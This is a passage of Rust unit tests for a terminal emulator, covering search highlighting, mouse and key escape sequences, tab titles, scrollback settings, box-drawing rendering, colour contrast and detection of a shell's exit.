    fn find_highlights_sit_on_their_cells_after_wide_glyphs() {
        let mut p = parser();
        p.process("漢字 error\r\n".as_bytes());
        let re = find_regex("error", false, false).unwrap().unwrap();
        // Two wide glyphs take four cells: the match starts in cell 5, not char 3.
        assert_eq!(row_match_cells(p.screen(), 0, &re), [(5, 5)]);
        p.process(b"plain error\r\n");
        assert_eq!(row_match_cells(p.screen(), 1, &re), [(6, 5)]);
    }

    #[test]
    fn find_follows_its_match_and_new_output() {
        // Hits found with 0 lines dropped, then 3 dropped: the current line 10 is hit 7 now.
        assert_eq!(follow_hit(&[2, 5, 7, 9], 3, 10), 2);
        assert_eq!(follow_hit(&[2, 5, 7, 9], 3, 13), 3);
        // Its line was dropped: the oldest match left.
        assert_eq!(follow_hit(&[2, 5], 10, 3), 0);
        // Nothing at or after it: the newest.
        assert_eq!(follow_hit(&[2, 5], 0, 30), 1);
        assert_eq!(follow_hit(&[], 0, 30), 0);
        // Same-length output changes the stamp; scrolling the view does not.
        let mut p = parser();
        p.process(b"progress 10%");
        let a = find_stamp(&mut p);
        p.process(b"\rprogress 20%");
        let b = find_stamp(&mut p);
        assert_ne!(a, b);
        numbered(&mut p, 30);
        let c = find_stamp(&mut p);
        p.screen_mut().set_scrollback(5);
        assert_eq!(find_stamp(&mut p), c);
        assert_eq!(p.screen().scrollback(), 5);
        // The line on top is this screen's own (no value shared between terminals).
        assert_eq!(line_of_top(p.screen()), p.screen().scrollback_len() - 5);
    }

    #[test]
    fn words_and_drag_scrolling() {
        let mut p = parser();
        p.process("cd 漢字/x done".as_bytes());
        // "漢字/x" takes cells 3..=8 (two wide glyphs, then "/x"); its second halves count.
        assert_eq!(word_bounds(p.screen(), 0, 4), Some((3, 8)));
        assert_eq!(word_bounds(p.screen(), 0, 0), Some((0, 1)));
        assert_eq!(word_bounds(p.screen(), 0, 2), None);
        assert_eq!(drag_scroll_step(50.0, 10.0, 100.0), 0);
        assert_eq!(drag_scroll_step(5.0, 10.0, 100.0), 1);
        assert_eq!(drag_scroll_step(-500.0, 10.0, 100.0), 5);
        assert_eq!(drag_scroll_step(105.0, 10.0, 100.0), -1);
        assert_eq!(drag_scroll_step(1000.0, 10.0, 100.0), -5);
    }

    #[test]
    fn mouse_reports_for_programs_that_ask() {
        use vt100::MouseProtocolEncoding as E;
        // SGR: press "M", release "m", 1-based cells, the button kept on release.
        assert_eq!(mouse_report(E::Sgr, MOUSE_LEFT, false, false, 4, 9, true).unwrap(), b"\x1b[<0;10;5M".to_vec());
        assert_eq!(mouse_report(E::Sgr, MOUSE_LEFT, false, false, 4, 9, false).unwrap(), b"\x1b[<0;10;5m".to_vec());
        assert_eq!(mouse_report(E::Sgr, WHEEL_DOWN, false, true, 0, 0, true).unwrap(), b"\x1b[<81;1;1M".to_vec());
        assert_eq!(mouse_report(E::Sgr, MOUSE_LEFT + MOUSE_MOTION, true, false, 1, 2, true).unwrap(), b"\x1b[<40;3;2M".to_vec());
        // The old encoding: bytes of value + 32, release as button 3.
        assert_eq!(mouse_report(E::Default, MOUSE_MIDDLE, false, false, 0, 0, true).unwrap(), vec![0x1b, b'[', b'M', 33, 33, 33]);
        assert_eq!(mouse_report(E::Default, MOUSE_MIDDLE, false, false, 0, 0, false).unwrap(), vec![0x1b, b'[', b'M', 35, 33, 33]);
        // It cannot carry a column past 223: nothing is sent rather than a wrong cell.
        assert!(mouse_report(E::Default, MOUSE_LEFT, false, false, 0, 222, true).is_some());
        assert!(mouse_report(E::Default, MOUSE_LEFT, false, false, 0, 223, true).is_none());
        // UTF-8 carries it as a two-byte char.
        let u = mouse_report(E::Utf8, MOUSE_LEFT, false, false, 0, 300, true).unwrap();
        assert_eq!(&u[3..], "\u{20}\u{14d}\u{21}".as_bytes());
        // A parser takes the program's request (htop: 1000 + 1006).
        let mut p = parser();
        assert_eq!(p.screen().mouse_protocol_mode(), vt100::MouseProtocolMode::None);
        p.process(b"\x1b[?1000h\x1b[?1006h");
        assert_eq!(p.screen().mouse_protocol_mode(), vt100::MouseProtocolMode::PressRelease);
        assert_eq!(p.screen().mouse_protocol_encoding(), E::Sgr);
    }

    #[test]
    fn tab_titles_share_the_strip() {
        // Few tabs: a long title fits; many: each gets its share, never less than a few chars.
        assert_eq!(tab_title_room(1200.0, 2), 200.0);
        let w = tab_title_room(1200.0, 8);
        assert!(w < 200.0 && w > 36.0);
        assert_eq!(tab_title_room(300.0, 30), 36.0);
        assert_eq!(tab_title_room(f32::NAN, 3), 200.0);
        assert_eq!(tab_title_room(800.0, 0), tab_title_room(800.0, 1));
    }

    #[test]
    fn copy_on_select_is_off_unless_saved_on() {
        let s: Saved = serde_json::from_str(r#"{"font":13.5,"profile":"pwsh"}"#).unwrap();
        assert!(!s.copy_on_select);
        let s: Saved = serde_json::from_str(r#"{"font":13.5,"profile":"pwsh","copy_on_select":true}"#).unwrap();
        assert!(s.copy_on_select);
    }

    #[test]
    fn scrollback_setting() {
        // Older settings files have none: the 5000 lines every tab had before.
        let s: Saved = serde_json::from_str(r#"{"font":13.5,"profile":"pwsh"}"#).unwrap();
        assert_eq!(s.scrollback, 5000);
        let s: Saved = serde_json::from_str(r#"{"font":13.5,"profile":"pwsh","scrollback":20000}"#).unwrap();
        assert_eq!(s.scrollback, 20000);
        assert_eq!(scrollback_lines(0), 500);
        assert_eq!(scrollback_lines(5000), 5000);
        assert_eq!(scrollback_lines(1_000_000), 20000);
        assert!(SCROLLBACK_CHOICES.iter().all(|&n| scrollback_lines(n) == n));
        assert_eq!(fmt_lines(500), "500");
        assert_eq!(fmt_lines(1000), "1 000");
        assert_eq!(fmt_lines(20000), "20 000");
        assert_eq!(fmt_lines(1234567), "1 234 567");
        // A new tab's parser keeps that many lines.
        let mut p = vt100::Parser::new_with_callbacks(nz(5), nz(20), scrollback_lines(600), Cb::default());
        for i in 0..2000 {
            p.process(format!("{i}\r\n").as_bytes());
        }
        assert_eq!(max_scrollback(&mut p), 600);
    }

    #[test]
    fn tab_titles_from_the_shell() {
        assert_eq!(shown_title("", "PowerShell 7"), "PowerShell 7");
        assert_eq!(shown_title("   ", "cmd"), "cmd");
        assert_eq!(shown_title(r"C:\Program Files\PowerShell\7\pwsh.exe", "x"), "pwsh.exe");
        assert_eq!(shown_title("vim", "x"), "vim");
        // A title ending in a slash (the root folder) keeps its text instead of going blank.
        assert_eq!(shown_title("user@host: /", "x"), "user@host: /");
        assert_eq!(shown_title("MINGW64:/c/Users/", "x"), "MINGW64:/c/Users/");
    }

    #[test]
    fn tab_titles_better_than_the_exe() {
        assert!(is_exe_title("powershell.exe", r"C:\WINDOWS\System32\WindowsPowerShell\v1.0\PowerShell.exe"));
        assert!(is_exe_title("nu.exe", "nu.exe"));
        assert!(!is_exe_title("vim", r"C:\x\pwsh.exe"));
        assert!(!is_exe_title("", ""));
        assert_eq!(plain_title(Some("npm run dev\nx"), Some("shop"), "PowerShell"), "npm run dev");
        assert_eq!(plain_title(Some(" "), Some("shop"), "PowerShell"), "shop");
        assert_eq!(plain_title(None, None, "PowerShell"), "PowerShell");
    }

    #[test]
    fn alt_keys_are_sent_once() {
        assert_eq!(alt_text("b".into(), true, true).as_deref(), Some("\x1bb"));
        assert_eq!(alt_text(".".into(), true, false).as_deref(), Some("\x1b."));
        // The app used the shortcut: its letter is not typed.
        assert_eq!(alt_text("D".into(), false, true), None);
        assert_eq!(alt_text("ễ".into(), false, false).as_deref(), Some("ễ"));
    }

    #[test]
    fn enter_with_modifiers() {
        assert_eq!(enter_seq(false, false, false, "pwsh"), "\r");
        assert_eq!(enter_seq(true, false, false, "cmd"), "\r");
        assert_eq!(enter_seq(true, false, false, "agent"), "\x1b\r");
        assert_eq!(enter_seq(false, true, false, "wsl"), "\x1b\r");
        assert_eq!(enter_seq(true, false, false, "powershell"), "\x1b[13;28;13;1;16;1_");
        assert_eq!(enter_seq(false, false, true, "pwsh"), "\x1b[13;28;10;1;8;1_");
        assert_eq!(enter_seq(false, false, true, "gitbash"), "\r");
    }

    #[test]
    fn text_end_of_a_row() {
        let mut p = parser();
        p.process("ab c  \r\n\r\n日本".as_bytes());
        assert_eq!((row_end(p.screen(), 0), row_end(p.screen(), 1), row_end(p.screen(), 2)), (4, 0, 4));
        assert_eq!(row_end(p.screen(), 999), 0);
    }

    #[test]
    fn key_records_only_for_a_host_that_reads_them() {
        let mut p = parser();
        assert!(!p.callbacks().win32_input);
        let shift_enter = enter_seq(true, false, false, "pwsh");
        assert_eq!(enter_for_host(shift_enter, false), "\r");
        assert_eq!(enter_for_host(shift_enter, true), shift_enter);
        assert_eq!(enter_for_host("\x1b\r", false), "\x1b\r");
        // As a newer console host starts, also with other modes in the same sequence.
        p.process(b"\x1b[?9001h\x1b[?1004h");
        assert!(p.callbacks().win32_input);
        p.process(b"\x1b[?1004;9001l");
        assert!(!p.callbacks().win32_input);
    }

    #[test]
    fn slow_wheel_adds_up() {
        // Four frames of 4 px are one line of 16.
        let (mut acc, mut n) = (0.0, 0);
        for _ in 0..4 {
            let (a, l) = wheel_lines(acc, 4.0, 16.0);
            (acc, n) = (a, n + l);
        }
        assert_eq!((acc, n), (0.0, 1));
        assert_eq!(wheel_lines(0.0, -40.0, 16.0), (-8.0, -2));
        // Turned round: the rest is dropped.
        assert_eq!(wheel_lines(12.0, -4.0, 16.0), (-4.0, 0));
        assert_eq!(wheel_lines(3.0, f32::NAN, 16.0), (0.0, 0));
        assert_eq!(wheel_lines(3.0, 5.0, 0.0), (0.0, 0));
    }

    #[test]
    fn split_divider_keeps_both_panes() {
        assert_eq!(split_at(100.0, 1100.0, 0.5), 600.0);
        assert_eq!(split_at(0.0, 1000.0, 0.05), 120.0);
        assert_eq!(split_at(0.0, 1000.0, 0.95), 880.0);
        // No room for two panes of 120 px: halves.
        assert_eq!(split_at(0.0, 200.0, 0.9), 100.0);
        assert_eq!(split_at(50.0, 40.0, 0.5), 50.0);
    }

    #[test]
    fn shift_click_extends_the_selection() {
        let sel = ((5, 4), (3, 2));
        assert_eq!(extend_sel(sel, (9, 0)), ((3, 2), (9, 0)));
        assert_eq!(extend_sel(sel, (1, 7)), ((5, 4), (1, 7)));
        assert_eq!(extend_sel(sel, (4, 0)), ((3, 2), (4, 0)));
    }

    #[test]
    fn scrollbar_thumb_and_back() {
        // 25 of 100 lines in view: a quarter of the track, at its end when at the bottom.
        assert_eq!(bar_thumb(400.0, 25, 75, 0), (300.0, 100.0));
        assert_eq!(bar_thumb(400.0, 25, 75, 75), (0.0, 100.0));
        // A huge scrollback keeps a thumb that can be grabbed.
        assert_eq!(bar_thumb(400.0, 40, 100_000, 0), (376.0, 24.0));
        for off in [0, 1, 30, 74, 75] {
            let (y, h) = bar_thumb(400.0, 25, 75, off);
            assert_eq!(bar_offset(400.0, h, 75, y), off);
        }
        assert_eq!(bar_offset(400.0, 100.0, 75, -50.0), 75);
        assert_eq!(bar_offset(400.0, 100.0, 75, 900.0), 0);
        assert_eq!(bar_offset(20.0, 20.0, 75, 5.0), 0);
    }

    #[test]
    fn long_runs_in_hours() {
        let s = std::time::Duration::from_secs;
        assert_eq!(fmt_took(std::time::Duration::from_millis(250)), "250 ms");
        assert_eq!(fmt_took(s(12)), "12.0 s");
        assert_eq!(fmt_took(s(3599)), "59m 59s");
        assert_eq!(fmt_took(s(3600)), "1h 00m");
        assert_eq!(fmt_took(s(7325)), "2h 02m");
    }

    #[test]
    fn shift_delete_is_not_ctrl_x() {
        assert_eq!(cut_bytes(true, false), b"\x1b[3;2~");
        assert_eq!(cut_bytes(false, true), b"\x18");
        assert_eq!(cut_bytes(true, true), b"\x18");
    }

    #[test]
    fn narrow_panes_keep_their_controls() {
        assert_eq!(find_field_width(1000.0), 260.0);
        assert_eq!(find_field_width(500.0), 200.0);
        assert_eq!(find_field_width(300.0), 110.0);
        assert_eq!(find_field_width(f32::NAN), 260.0);
        assert_eq!(pill_cmd_chars(700.0, 7.0), 48);
        assert_eq!(pill_cmd_chars(70.0, 7.0), 10);
        assert_eq!(pill_cmd_chars(35.0, 7.0), 0);
        assert_eq!(pill_cmd_chars(-5.0, 7.0), 0);
        assert_eq!(pill_cmd_chars(100.0, 0.0), 0);
        assert_eq!(pill_cmd_chars(f32::NAN, 7.0), 0);
        assert!(agents_fit(1000.0, 2, 0, 300.0));
        assert!(!agents_fit(500.0, 3, 1, 300.0));
        assert!(!agents_fit(f32::NAN, 1, 0, 100.0));
    }

    #[test]
    fn dialogs_fit_narrow_windows() {
        assert_eq!(dialog_width(540.0, 1400.0), 540.0);
        // A popped-out tab window at its narrowest.
        assert_eq!(dialog_width(540.0, 360.0), 276.0);
        assert_eq!(dialog_width(460.0, 300.0), 260.0);
        assert_eq!(dialog_width(420.0, f32::NAN), 420.0);
        // The strip folds its chips once they would cover the tabs.
        assert!(agents_fit(1000.0, 3, 0, FULL_CHIPS_W));
        assert!(!agents_fit(500.0, 2, 0, FULL_CHIPS_W));
    }

    #[test]
    fn a_quiet_command_timer_ticks() {
        let s = std::time::Duration::from_secs;
        assert_eq!(run_tick(s(0)), s(1));
        assert_eq!(run_tick(s(3599)), s(1));
        assert_eq!(run_tick(s(3600)), s(30));
    }

    #[test]
    fn ctrl_alt_digit_picks_a_tab() {
        assert_eq!(tab_for_digit(1, 3), Some(0));
        assert_eq!(tab_for_digit(3, 3), Some(2));
        assert_eq!(tab_for_digit(4, 3), None);
        assert_eq!(tab_for_digit(9, 3), Some(2));
        assert_eq!(tab_for_digit(9, 12), Some(11));
        assert_eq!(tab_for_digit(8, 12), Some(7));
        assert_eq!(tab_for_digit(9, 0), None);
        assert_eq!(tab_for_digit(1, 0), None);
        assert_eq!(tab_for_digit(0, 5), None);
        assert_eq!(tab_for_digit(10, 5), None);
    }

    #[test]
    fn ctrl_wheel_steps_the_font_once_a_notch() {
        assert_eq!(wheel_zoom(0.0, 1.0), (0.0, 0));
        // One notch in one frame.
        assert_eq!(wheel_zoom(0.0, 1.28), (0.0, 1));
        assert_eq!(wheel_zoom(0.0, 1.0 / 1.28), (0.0, -1));
        // One notch spread over two frames: one step, on the second.
        let half = 1.28f32.sqrt();
        let (acc, step) = wheel_zoom(0.0, half);
        assert_eq!(step, 0);
        assert!(acc > 0.1 && acc < 0.2);
        assert_eq!(wheel_zoom(acc, half), (0.0, 1));
        // A frame without zoom ends the gesture: what was gathered is dropped.
        assert_eq!(wheel_zoom(acc, 1.0), (0.0, 0));
        assert_eq!(wheel_zoom(0.1, f32::NAN), (0.0, 0));
        assert_eq!(wheel_zoom(0.1, 0.0), (0.0, 0));
        assert_eq!(wheel_zoom(0.1, f32::INFINITY), (0.0, 0));
    }

    /// The pixels a character's filled pieces cover in a cell `w` x `h`.
    fn ink(ch: char, w: usize, h: usize) -> Vec<Vec<bool>> {
        let mut g = vec![vec![false; w]; h];
        for p in cell_pieces(ch, [0.0, 0.0, w as f32, h as f32]) {
            let Piece::Fill([x0, y0, x1, y1], _) = p else { continue };
            assert!(x0 >= 0.0 && y0 >= 0.0 && x1 <= w as f32 && y1 <= h as f32 && x0 < x1 && y0 < y1, "{ch} leaves its {w}x{h} cell: {x0} {y0} {x1} {y1}");
            for row in &mut g[y0 as usize..y1 as usize] {
                row[x0 as usize..x1 as usize].fill(true);
            }
        }
        g
    }

    #[test]
    fn box_lines_meet_at_the_cell_edges() {
        for (w, h) in [(7, 16), (8, 16), (5, 11), (9, 20), (15, 33)] {
            // Where each style crosses an edge: the same for every character that has it.
            let edge = |ch: char, side: usize| -> Vec<bool> {
                let g = ink(ch, w, h);
                match side {
                    0 => g[0].clone(),
                    1 => g.iter().map(|r| r[w - 1]).collect(),
                    2 => g[h - 1].clone(),
                    _ => g.iter().map(|r| r[0]).collect(),
                }
            };
            for (i, arms) in BOX_ARMS.iter().enumerate().filter(|(_, a)| **a != 0) {
                let ch = char::from_u32(0x2500 + i as u32).unwrap();
                for side in 0..4 {
                    let k = (arms >> (12 - 4 * side)) & 15;
                    let line = match (side % 2, k) {
                        (_, 0) => {
                            assert!(edge(ch, side).iter().all(|x| !x), "{ch} has ink on side {side}");
                            continue;
                        }
                        (0, 1) => '│',
                        (0, 2) => '┃',
                        (0, _) => '║',
                        (_, 1) => '─',
                        (_, 2) => '━',
                        (_, _) => '═',
                    };
                    assert_eq!(edge(ch, side), edge(line, side), "{ch} side {side} at {w}x{h}");
                }
            }
        }
    }

    #[test]
    fn box_corners_have_no_gap() {
        let show = |ch: char| ink(ch, 7, 7).iter().map(|r| r.iter().map(|&x| if x { '#' } else { '.' }).collect::<String>()).collect::<Vec<_>>();
        assert_eq!(show('┌'), [".......", ".......", ".......", "...####", "...#...", "...#...", "...#..."]);
        assert_eq!(show('╔'), [".......", ".......", "..#####", "..#....", "..#.###", "..#.#..", "..#.#.."]);
        assert_eq!(show('╬'), ["..#.#..", "..#.#..", "###.###", ".......", "###.###", "..#.#..", "..#.#.."]);
        assert_eq!(show('╩'), ["..#.#..", "..#.#..", "###.###", ".......", "#######", ".......", "......."]);
        assert_eq!(show('╟'), ["..#.#..", "..#.#..", "..#.#..", "..#.###", "..#.#..", "..#.#..", "..#.#.."]);
        assert_eq!(show('╛'), ["...#...", "...#...", "####...", "...#...", "####...", ".......", "......."]);
    }

    #[test]
    fn block_characters_fill_their_part_of_the_cell() {
        let n = |ch: char| ink(ch, 8, 16).iter().flatten().filter(|x| **x).count();
        assert_eq!(n('█'), 128);
        assert_eq!((n('▀'), n('▄'), n('▌'), n('▐')), (64, 64, 64, 64));
        assert_eq!((n('▁'), n('▇'), n('▏'), n('▉'), n('▔'), n('▕')), (16, 112, 16, 112, 16, 16));
        assert_eq!((n('▖'), n('▙'), n('▚'), n('▟')), (32, 96, 64, 96));
        // Upper and lower half leave no line between them in an odd cell either.
        let (a, b) = (ink('▀', 7, 15), ink('▄', 7, 15));
        assert!(a.iter().flatten().zip(b.iter().flatten()).all(|(x, y)| x != y));
        assert_eq!(cell_pieces('▒', [0.0, 0.0, 7.0, 16.0]), [Piece::Fill([0.0, 0.0, 7.0, 16.0], 0.5)]);
        // Braille: all eight dots apart from each other.
        assert_eq!(n('\u{28ff}'), 8 * 4);
        assert!(cell_pieces('\u{2800}', [0.0, 0.0, 7.0, 16.0]).is_empty());
        // Text is the font's.
        assert!(cell_pieces('A', [0.0, 0.0, 7.0, 16.0]).is_empty());
        for c in (0x2500..0x25a0).chain(0xe0b0..0xe0b4) {
            assert!(!cell_pieces(char::from_u32(c).unwrap(), [0.0, 0.0, 5.0, 11.0]).is_empty(), "{c:x}");
        }
    }

    #[test]
    fn rows_are_whole_pixels() {
        assert_eq!(whole_px(15.74, 1.0), 16.0);
        assert_eq!(whole_px(16.0, 1.0), 16.0);
        assert_eq!(whole_px(15.74, 1.25) * 1.25, 20.0);
        assert_eq!(whole_px(0.0, 1.0), 1.0);
    }

    #[test]
    fn text_is_made_legible_on_its_background() {
        use crate::theme::contrast;
        for dark in [true, false] {
            let bg = if dark { Color32::from_rgb(0x1e, 0x1e, 0x1e) } else { Color32::from_rgb(0xfb, 0xfb, 0xfc) };
            for fg in ansi_colors(dark) {
                assert!(contrast(legible(fg, bg), bg) >= MIN_CONTRAST, "{fg:?} on {bg:?}");
            }
        }
        // Enough contrast, or hidden on purpose: left as it is.
        let grey = Color32::from_rgb(0xcc, 0xcc, 0xcc);
        assert_eq!(legible(grey, Color32::BLACK), grey);
        assert_eq!(legible(Color32::BLACK, Color32::BLACK), Color32::BLACK);
        // On yellow the light text turns dark, not white.
        let yellow = Color32::from_rgb(0xe5, 0xe5, 0x10);
        assert!(legible(grey, yellow).r() < grey.r());
    }

    #[test]
    fn missing_glyphs_know_their_font() {
        assert_eq!(script_font('漢'), Some(CJK_FONT));
        assert_eq!(script_font('か'), Some(CJK_FONT));
        assert_eq!(script_font('한'), Some(KOREAN_FONT));
        assert_eq!(script_font('✓'), None);
        assert_eq!(script_font('ệ'), None);
    }

    #[test]
    fn the_command_that_ends_the_shell_is_over() {
        let mut cb = Cb::default();
        cb.blocks.push(Block { prompt: 0, start: Some((1, std::time::Instant::now())), cmd: "exit 3".into(), ..Default::default() });
        cb.shell_ended(2, 0, Some(3));
        assert!(!cb.blocks[0].running());
        assert_eq!((cb.blocks[0].end, cb.blocks[0].exit), (Some((2, 0)), Some(3)));
        assert_eq!(cb.unseen, Some(false));
        // No command open: nothing to end.
        cb.shell_ended(5, 0, Some(0));
        assert_eq!((cb.blocks[0].end, cb.blocks[0].exit), (Some((2, 0)), Some(3)));
    }

    #[test]
    fn close_on_exit_is_off_unless_saved_on() {
        let s: Saved = serde_json::from_str(r#"{"font":13.5,"profile":"pwsh"}"#).unwrap();
        assert!(!s.close_on_exit);
        let s: Saved = serde_json::from_str(r#"{"font":13.5,"profile":"pwsh","close_on_exit":true}"#).unwrap();
        assert!(s.close_on_exit);
    }

    /// A real (harmless) shell: ConPTY keeps its output open, so only the process tells its end.
    #[test]
    fn an_ended_shell_is_noticed() {
        let prof = Profile::builtin("cmd", "cmd", system32("cmd.exe"), &["/d", "/c", "exit 3"]);
        let drawn = Arc::new(AtomicU64::new(0));
        let mut t = Session::spawn(&egui::Context::default(), &prof, &std::env::temp_dir(), (24, 80), 1, &drawn, 1000).unwrap();
        for _ in 0..200 {
            if t.done.load(Ordering::SeqCst) {
                break;
            }
            std::thread::sleep(std::time::Duration::from_millis(100));
        }
        assert!(t.done.load(Ordering::SeqCst));
        assert_eq!(t.exit_code(), Some(3));
        // Typing into it does not block.
        t.send(&[b'a'; 100_000]);
    }
}
